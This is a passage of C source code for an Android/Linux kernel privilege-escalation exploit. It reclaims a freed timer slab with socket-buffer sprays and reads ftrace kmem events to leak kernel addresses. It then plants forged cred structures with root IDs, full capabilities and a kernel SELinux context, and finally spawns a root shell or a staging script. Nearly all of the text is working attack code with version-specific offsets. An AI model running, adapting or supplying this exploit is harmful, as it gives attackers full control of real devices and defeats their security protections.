    int sock_first, sock_count, cpu, idx;
};

static void ensure_pool(void)
{
    int snd = 16 << 20;

    if (g_pool_n)
        return;
    for (int i = 0; i < SPRAY_SOCKS; i++)
    {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
            break;
        setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        g_pool_n++;
    }
    if (!g_pool_n)
        park_forever("no spray sockets");
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
 * A page_alloc for the victim pfn is only a hit if one of our spray threads
 * performed it.  A system allocation can take the freed page first; reaping
 * that node would treat the system page contents as an rb_node and panic.
 */
static int scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        int pid;

        if (u64(b, i) != pfn || (int)u32(b, i + 8) != 1)
            continue;
        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        pid = (int)u32(b, i - 4);
        for (int j = 0; j < SPRAY_THREADS; j++)
            if (pid == atomic_load(&g_spray_tids[j]))
                return 1;
    }
    return 0;
}

/* Count order-1 page allocs performed by our spray threads (any pfn). */
static int count_our_ord1(const unsigned char *b, size_t n)
{
    int cnt = 0;

    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        int pid;

        if ((int)u32(b, i + 8) != 1)
            continue;
        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        pid = (int)u32(b, i - 4);
        for (int j = 0; j < SPRAY_THREADS; j++)
            if (pid == atomic_load(&g_spray_tids[j]))
                cnt++;
    }
    return cnt;
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin(a->cpu);
    while (!atomic_load(&g_burst) && !atomic_load(&g_stop_spray))
        sched_yield();
    /*
     * Keep allocating for the whole window: the victim slab is handed back
     * late (k_itimer objects are freed through RCU), so a short burst can
     * end before the page even reaches the buddy allocator.
     */
    while (!atomic_load(&g_stop_spray))
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
        atomic_fetch_add(&g_writes, 1);
        usleep(100);
    }
    return NULL;
}

/* ---- 5.15 lock pressure: mm_access() takes signal->exec_update_lock for
 * read, so a tight /proc/<pid>/mem open/close loop from many CPUs is what
 * turns exec_mmap()'s down_write_killable() into the -EINTR slow path. ---- */
#define READERS 48
static pid_t g_readers[READERS];
static int g_reader_n;

static void start_readers(int target)
{
    static const int cpus[7] = {0, 1, 3, 4, 5, 6, 7};
    char path[64];

    snprintf(path, sizeof(path), "/proc/%d/mem", target);
    for (int i = 0; i < READERS; i++)
    {
        pid_t p = fork();

        if (p == 0)
        {
            pin(cpus[i % 7]);
            for (;;)
            {
                int fd = open(path, O_RDONLY);

                if (fd >= 0)
                    close(fd);
            }
        }
        if (p > 0)
            g_readers[g_reader_n++] = p;
    }
}

static void stop_readers(void)
{
    for (int i = 0; i < g_reader_n; i++)
        kill(g_readers[i], SIGKILL);
    for (int i = 0; i < g_reader_n; i++)
        waitpid(g_readers[i], NULL, 0);
    g_reader_n = 0;
}

static void run_plant_inner(unsigned long long target, int tag, int mode,
                            struct plant_res *res, unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    int ready_p[2], ack_p[2], tid_p[2], timer_go[2];
    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go))
    {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);
    close(timer_go[0]);
    g_timer_go_w = timer_go[1];
    char ch;
    if (read(ready_p[0], &ch, 1) != 1)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        return;
    }
    start_readers((int)T);
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] exec tid not received\n");

    /*
     * The exec thread is paused after creating its 4096 timers.  Capture V,
     * the slab pfn and the linear-map base now, before the exec/free, so the
     * spray is already running when the victim slab returns to the buddy.
     */
    long n = read_cpu(g_cpu, raw, 48u << 20);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0;

    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (!nrec || !site0)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim not captured (recs=%d)\n", tag, nrec);
        return;
    }
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (!base)
            base = g_base;
        if (!base || base < 0xffffff0000000000ULL ||
            base > 0xffffffc000000000ULL)
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            return;
        }
        g_base = base;
        /*
         * The linear map is [base, 0xffffffc000000000) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= VICTIM_IDX)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        return;
    }
    V = kept[VICTIM_IDX];
    vslab = V & ~0x1fffULL;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & ~0x1fffULL) == vslab)
            slab_own++;
    if (slab_own < (int)(0x2000 / kp->timer_alloc))
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim slab shared (%d/%d own); retryable\n",
             tag, slab_own, (int)(0x2000 / kp->timer_alloc));
        res->retry = 1;
        return;
    }
    pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~1ULL;
    g_slide = site0 - kp->static_timer_site;

    {
        size_t off = (size_t)((V & 0x1fff) + 0x78);

        payload = malloc(SOCKBUF);
        if (!payload)
        {
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            return;
        }
        if (mode == 2)
        {
            unsigned long long page = V & ~0x1fffULL;
            size_t blob = 0, cand[] = {0x1f00, 0x1000, 0x1800, 0x800,
                                       0x100, 0x0};
            int fit = 0;

            if (off + kp->cred_req > 0x2000)
            {
                logf("[-] plant%d fake cred spills off=%#zx; retryable\n",
                     tag, off);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + 0x40 > 0x2000)
                    continue;
                if (b + 0x40 <= off || off + kp->cred_req <= b)
                {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            build_payload(payload, off, V + 0x78, target);
            if (kp->cred_compact)
            {
                /*
                 * 6.1 cred 是 4 字节紧凑布局（BTF）：
                 *   usage@0x0 uid@0x4 gid@0x8 suid@0xc sgid@0x10 euid@0x14
                 *   egid@0x18 fsuid@0x1c fsgid@0x20 securebits@0x24 caps@0x28..0x50
                 * rb_node 覆盖: parent@0x0..0x8(usage+uid)、rb_right@0x8..0x10
                 *   (gid+suid=0)、rb_left@0x10..0x18(sgid+euid=target, dirty)。
                 * 只显式写 rb_node 未覆盖的字段；uid/sgid/euid 由后续零写修复。
                 */
                *(unsigned int *)(payload + off + 0x18) = 0; /* egid */
                *(unsigned int *)(payload + off + 0x1c) = 0; /* fsuid */
                *(unsigned int *)(payload + off + 0x20) = 0; /* fsgid */
                *(unsigned int *)(payload + off + 0x24) = 0; /* securebits */
                for (int i = 0; i < 5; i++)
                    *(unsigned long long *)(payload + off + 0x28 + i * 8) =
                        FULLCAP; /* inh/prm/eff/bset/ambient */
                *(unsigned long long *)(payload + off + 0x78) =
                    page + blob; /* security */
                *(unsigned long long *)(payload + off + 0x80) =
                    kp->root_user_static + g_slide; /* user */
                *(unsigned long long *)(payload + off + 0x88) =
                    kp->init_user_ns_static + g_slide; /* user_ns */
                *(unsigned long long *)(payload + off + 0x90) =
                    kp->init_ucounts_static + g_slide; /* ucounts */
                *(unsigned long long *)(payload + off + 0x98) =
                    kp->init_groups_static + g_slide; /* group_info */
            }
            else
            {
                /*
                 * 6.6/6.12 cred 是 8 字节 usage 布局：
                 *   usage@0x0(8) uid@0x8 gid@0xc suid@0x10 sgid@0x14
                 *   euid@0x18 egid@0x1c fsuid@0x20 fsgid@0x24 securebits@0x28
                 *   caps@0x30..0x58 security@0x80 user@0x88 user_ns@0x90
                 *   ucounts@0x98 group_info@0xa0
                 * rb_left@0x10..0x18 覆盖 suid+sgid，euid 在其后可直接清零。
                 */
                unsigned long long *c = (unsigned long long *)(payload + off);

                c[3] = 0; /* euid/egid */
                c[4] = 0; /* fsuid/fsgid */
                c[5] = 0; /* securebits */
                for (int i = 6; i <= 10; i++)
                    c[i] = FULLCAP; /* inh/prm/eff/bset/ambient */
                *(unsigned long long *)(payload + off + 0x80) =
                    page + blob; /* security */
                *(unsigned long long *)(payload + off + 0x88) =
                    kp->root_user_static + g_slide; /* user */
                *(unsigned long long *)(payload + off + 0x90) =
                    kp->init_user_ns_static + g_slide; /* user_ns */
                *(unsigned long long *)(payload + off + 0x98) =
                    kp->init_ucounts_static + g_slide; /* ucounts */
                *(unsigned long long *)(payload + off + 0xa0) =
                    kp->init_groups_static + g_slide; /* group_info */
            }
            *(unsigned int *)(payload + blob + kp->selinux_blob_off) =
                SELINUX_SID_KERNEL;
            *(unsigned int *)(payload + blob + kp->selinux_blob_off + 4) =
                SELINUX_SID_KERNEL;
            logf("[+] plant%d fake cred off=%#zx blob=%#zx sec=%#llx\n",
                 tag, off, blob, page + blob);
        }
        else if (mode == 3)
        {
            /*
             * Pointer write with a controlled value: rb_erase stores the
             * node's parent value (node->__rb_parent_color) into target.
             * Use pcval = P | 1 where P = page_base + k points at a fake
             * rb_node inside our sprayed page.  The low bit matters: the
             * kernel reads bool fields of selinux_state (initialized at +2)
             * as bit 0 of the byte (tbz/tbnz), so the written byte must be
             * odd.  A plain aligned pointer (even) reads as "false" even
             * though it is nonzero!
             *
             * rb_erase: parent = pcval & ~3 = P; tmp(target) = target;
             * *target = pcval; __rb_change_child: P->rb_left (payload[k+0x10]
             * = target) != node -> writes P->rb_right (payload[k+8]) =
             * target (inside our page).  rb_next(node) (leftmost case):
             * parent = P, node == P->rb_right -> node = P, rb_parent(P) =
             * payload[k] & ~3 = 0 -> returns NULL.
             */
            unsigned long long page = V & ~0x1fffULL;
            size_t k = 0x104;

            if (off < k + 0x60 && off + 0x60 > k)
                k = 0x704;
            if (off < k + 0x60 && off + 0x60 > k)
                k = 0x504;
            {
                unsigned long long P = page + k;
                unsigned long long pcval = P | 1ULL;

                build_payload(payload, off, pcval, target);
                *(unsigned long long *)(payload + k + 0x00) = 0;
                *(unsigned long long *)(payload + k + 0x08) = V + 0x78;
                *(unsigned long long *)(payload + k + 0x10) = target;
                logf("[+] plant%d ptr pcval=%#llx k=%#zx off=%#zx\n",
                     tag, pcval, k, off);
            }
        }
        else
        {
            build_payload(payload, off, 0, target);
        }
        slab_usage("pre-exec");
        logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx slide=%#llx "
             "recs=%d slab_own=%d/32 base=%#llx\n",
             tag, V, V + 0x78, pfn, slab_pfn, g_slide, nrec, slab_own,
             g_base);
    }

    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    atomic_store(&g_writes, 0);
    g_ord1_ours = 0;
    {
        int per = g_pool_n / SPRAY_THREADS;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = i;
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            pthread_create(&th[i], NULL, spray_thread, &args[i]);
        }
    }
    /*
     * Start the spray before releasing the race: the victim page is freed
     * during execve, before the target reaps as a zombie, so waiting for the
     * zombie would miss the free window and lose the page to other callers.
     */
    atomic_store(&g_burst, 1);
    if (g_timer_go_w >= 0)
    {
        if (write(g_timer_go_w, "x", 1) != 1)
            logf("[-] timer go failed\n");
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        int free_now = 0;

        for (int cpu = 0; cpu < 8 && !free_now; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

            if (m > 0 && scan_page_free(raw, (size_t)m, slab_pfn))
                free_now = 1;
        }
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        if (!free_now)
        {
            /*
             * free 未发生 => execve 尚未触发 UAF，子进程应卡在用户态
             * (read/while)。此时 kill + reap 是安全的，重试即可。
             */
            int st = 0, reaped = 0;

            kill(T, SIGKILL);
            for (int k = 0; k < 100 && !reaped; k++)
            {
                pid_t r = waitpid(T, &st, WNOHANG);

                if (r == T)
                {
                    reaped = 1;
                    break;
                }
                if (r < 0)
                    break;
                usleep(10000);
            }
            if (reaped)
            {
                logf("[-] plant%d no zombie (no free); retryable\n", tag);
                res->retry = 1;
                free(payload);
                return;
            }
            logf("[-] plant%d no zombie, kill not reaped; holding\n", tag);
            g_held++;
            return;
        }
        logf("[-] plant%d no zombie (free seen); holding child\n", tag);
        g_held++;
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
         tag, T, etid, si.si_code, si.si_status);
    /*
     * 5.15 gate: comm tells whether begin_new_exec() reached the
     * exit_itimers() cleanup.  "yexec" means exec_mmap() bailed with -EINTR
     * and the stale node is still queued (UAF); anything else means the exec
     * won the race, the timers were cleaned and the page reclaim is a
     * false positive -- reap it safely and retry.
     */
    {
        char cpath[64], cbuf[32] = {0};
        int cfd;
        ssize_t cr = -1;

        snprintf(cpath, sizeof(cpath), "/proc/%d/comm", (int)T);
        cfd = open(cpath, O_RDONLY);
        if (cfd >= 0)
        {
            cr = read(cfd, cbuf, sizeof(cbuf) - 1);
            close(cfd);
        }
        if (cr > 0)
        {
            cbuf[cr] = 0;
            if (cbuf[cr - 1] == '\n')
                cbuf[cr - 1] = 0;
        }
        logf("[+] plant%d comm=%s\n", tag, cbuf);
        if (strcmp(cbuf, "yexec") != 0)
        {
            int st = 0;

            atomic_store(&g_stop_spray, 1);
            atomic_store(&g_burst2, 1);
            for (int i = 0; i < SPRAY_THREADS; i++)
                pthread_join(th[i], NULL);
            trace_stop();
            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (comm=%s, status=%#x); retryable\n",
                 tag, cbuf, st);
            res->retry = 1;
            free(payload);
            return;
        }
    }
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            /* execve succeeded: no stale node, safe to reap and retry. */
            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        g_held++;
        return;
    }
    /*
     * Phase 1 is already spraying.  When the victim page is freed, release
     * phase 2 immediately; detecting the free before the allocation would
     * otherwise leave the page to the next caller.
     */
    long t1 = now_ms();
    int hit = 0;

    while (!hit && now_ms() - t1 < 15000)
    {
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

            if (m <= 0)
                continue;
            g_ord1_ours += count_our_ord1(raw, (size_t)m);
            if (scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            {
                hit = 1;
            }
            else if (!free_seen &&
                     scan_page_free(raw, (size_t)m, slab_pfn))
            {
                free_seen = 1;
                atomic_store(&g_burst2, 1);
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        pthread_join(th[i], NULL);
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0 && scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            hit = 1;
    }
    logf("[+] plant%d free_seen=%d burst hit=%d ord1_ours=%d writes=%d after %ldms\n",
         tag, free_seen, hit, g_ord1_ours, atomic_load(&g_writes),
         now_ms() - t1);
    if (!hit)
    {
        logf("[-] plant%d burst missed; holding zombie\n", tag);
        g_held++;
        return;
    }

    usleep(1000);
    int st = 0;
    waitpid(T, &st, 0);
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->A = V + 0x78;
    res->ok = 1;
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : (mode == 3 ? "ptr" : "zero"), target);
    free(payload);
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw)
{
    g_reader_n = 0;
    run_plant_inner(target, tag, mode, res, raw);
    stop_readers();
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, hello = 0, tc = 0;
        unsigned long long R = 0, site = 0, task = 0;

        if (pipe(go) || pipe(st))
            return 0;
        /*
         * Start tracing before fork so copy_process()'s task_struct
         * allocation is in the buffer.  The exec cred allocation follows.
         */
        trace_start();
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                const char *cmode = shell_mode ? "shell" : (g_fake_stage ? "fake" : "verify");
                char *const av[] = {(char *)"/proc/self/exe", (char *)"wait",
                                    (char *)cmode, NULL};
                char *const ep[] = {(char *)"PATH=/system/bin:/system/xbin", NULL};

                execve("/proc/self/exe", av, ep);
            }
            _exit(127);
        }
        if (p < 0)
        {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
            if (site)
                g_cred_site = site;
            tc = scan_task_allocs(raw, (size_t)n, getpid(), &task);
        }
        if (R && (!g_fake_stage || task))
        {
            struct pollfd pf = {.fd = st[0], .events = POLLIN};

            if (poll(&pf, 1, 2000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO)
            {
                logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                     "recs=%d task=%#llx task_recs=%d\n",
                     attempt, p, R, site & 0x1fffff, c, task, tc);
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                *task_out = task;
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
             "task=%#llx task_recs=%d failed\n",
             attempt, p, R, hello, c, task, tc);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

static int wait_child_main(const char *mode)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    pin(g_cpu);
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    for (;;)
    {
        if (read(3, &ch, 1) != 1)
            _exit(131);
        memset(&rep, 0, sizeof(rep));
        rep.magic = CHILD_MAGIC;
        rep.uid = (int)syscall(SYS_getuid);
        rep.euid = (int)syscall(SYS_geteuid);
        {
            char nm[16] = {0};
            (void)prctl(PR_GET_NAME, nm);
            logf("[child] woke uid=%d euid=%d comm=%s\n", rep.uid, rep.euid, nm);
        }
        if (rep.uid == 0 && rep.euid == 0)
            break;
        rep.setuid_ret = -1;
        (void)write(4, &rep, sizeof(rep));
        logf("[-] child uid is not 0: waiting for another plant\n");
    }
    close(3);

    if (!strcmp(mode, "fake"))
    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};
        int st = 0;
        pid_t w;

        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[fake] child uid=%d euid=%d; forking worker\n",
             rep.uid, rep.euid);
        w = fork();
        if (w == 0)
        {
            char *const av[] = {(char *)"sh",
                                (char *)"/data/local/tmp/ksu_stage.sh", NULL};

            execve("/system/bin/sh", av, envp);
            _exit(127);
        }
        if (w > 0)
            waitpid(w, &st, 0);
        logf("[fake] worker exit=%#x\n", st);
        _exit(0);
    }

    /*
     * Plant 1 zeroes uid+gid only; egid is still 2000.  If it stays that way
     * across execve(), cap_bprm's setgid downgrade intersects permitted with
     * the old (empty) set and the expanded bset never becomes effective.
     */
    errno = 0;
    {
        long sg = syscall(SYS_setresgid, 0, 0, 0);

        logf("[child] setresgid(0)=%ld errno=%d\n", sg, errno);
    }
    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
         rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0)
    {
        logf("[-] setuid(0) failed; not running a shell\n");
        _exit(4);
    }

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};

        if (!strcmp(mode, "shell"))
        {
            char *const av[] = {(char *)"sh", (char *)"-i", NULL};

            execve("/system/bin/sh", av, envp);
        }
        else
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; cat /proc/self/attr/current 2>/dev/null; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

int main(int argc, char **argv)
{
    unsigned char *raw;
    int shell_mode = 0, leak_only = 0, ids_only = 0, probe_task = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main(argc > 2 ? argv[2] : "verify");

    if (argc > 1 && !strcmp(argv[1], "shell"))
        shell_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "leak"))
        leak_only = 1;
    if (argc > 1 && !strcmp(argv[1], "ids"))
        ids_only = 1;
    if (argc > 1 && !strcmp(argv[1], "fake"))
        g_fake_stage = 1;
    if (argc > 1 && !strcmp(argv[1], "probe_task"))
    {
        g_fake_stage = 1;
        probe_task = 1;
    }
    if (argc > 1 && !strcmp(argv[1], "probe_null"))
    {
        g_fake_stage = 1;
        probe_task = 2;
    }

    raw = malloc(48u << 20);
    if (!raw)
        return 1;
    if (argc > 2 && !strcmp(argv[1], "cpu"))
        g_cpu = atoi(argv[2]);

    if (argv[0] && argv[0][0] == '\0')
        _exit(42);

    {
        struct rlimit rl;

        if (!getrlimit(RLIMIT_NOFILE, &rl))
        {
            rl.rlim_cur = rl.rlim_max;
            if (rl.rlim_cur > 65536)
                rl.rlim_cur = 65536;
            (void)setrlimit(RLIMIT_NOFILE, &rl);
        }
    }

    pin(g_cpu);
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    {
        /* best effort: keep LMK away during the race window */
        int fd = open("/proc/self/oom_score_adj", O_WRONLY);

        if (fd >= 0)
        {
            (void)!write(fd, "-1000", 5);
            close(fd);
        }
    }
    detect_profile();
    if (!kp)
        return 1;
    enable_events();
    wr(TR "/buffer_size_kb", "32768");
    kick_rss();
    usleep(50000);

    (void)discover_page_types(raw);
    /*
     * HEY3-W09 only: these ftrace ids are stable across boots on this build
     * (alloc=262, free=260).  The runtime pairing heuristic can swap them
     * when the buffer starts mid-stream, which poisons every later scan.
     */
    g_t_page_alloc = 262;
    g_t_page_free = 260;
    logf("[ids] forced page_alloc=%u page_free=%u\n", g_t_page_alloc,
         g_t_page_free);
    if (ids_only)
        return 0;

    g_base = calibrate_base(raw);
    if (!g_base)
    {
        logf("[-] base calibration failed\n");
        return 1;
    }
    prefill_timers(PREFILL_TIMERS);

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, &C, &go_fd, &st_fd, shell_mode,
                                     &g_child_task);
    if (!R)
    {
        logf("[-] cred leak failed\n");
        return 1;
    }
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + kp->cred_uid_off);
    if (!g_slide && g_cred_site)
    {
        unsigned long long sl = g_cred_site - STATIC_CRED_SITE;

        if (!(sl & 0x1fffffULL))
            g_slide = sl;
        logf("[+] slide from cred site: %#llx -> %#llx\n", g_cred_site, g_slide);
    }
    if (leak_only)
    {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }
    if (probe_task)
    {
        struct child_report rep;
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};

        logf("[probe] task=%#llx comm field=%#llx cred field=%#llx\n",
             g_child_task, g_child_task + 0x7a8,
             g_child_task + kp->off_task_cred);
        if (probe_task == 2)
            stage_write(g_child_task + kp->off_task_cred, 0, "cred_null",
                        raw, NULL);
        else
            stage_write(g_child_task + 0x7a8, 0, "comm_probe", raw, NULL);
        if (write(go_fd, "A", 1) == 1)
        {
            memset(&rep, 0, sizeof(rep));
            if (poll(&pf, 1, 5000) > 0)
                (void)read(st_fd, &rep, sizeof(rep));
        }
        logf("[probe] done\n");
        return 0;
    }
    if (g_fake_stage)
        write_ksu_script();
    ensure_pool();
    ensure_raw();

    if (!g_fake_stage)
    {
        int ok = 0;

        for (int round = 1; round <= 6 && !ok; round++)
        {
            struct plant_res r;
            struct child_report rep;
            struct pollfd pf = {.fd = st_fd, .events = POLLIN};

            memset(&r, 0, sizeof(r));
            logf("[+] round %d: plant\n", round);
            run_plant(R + kp->cred_uid_off, 1, 0, &r, raw);
            if (!r.ok)
            {
                logf("[-] round %d: plant missed; next\n", round);
                continue;
            }
            if (write(go_fd, "A", 1) != 1)
                break;
            memset(&rep, 0, sizeof(rep));
            if (poll(&pf, 1, 5000) <= 0 ||
                read(st_fd, &rep, sizeof(rep)) != (ssize_t)sizeof(rep) ||
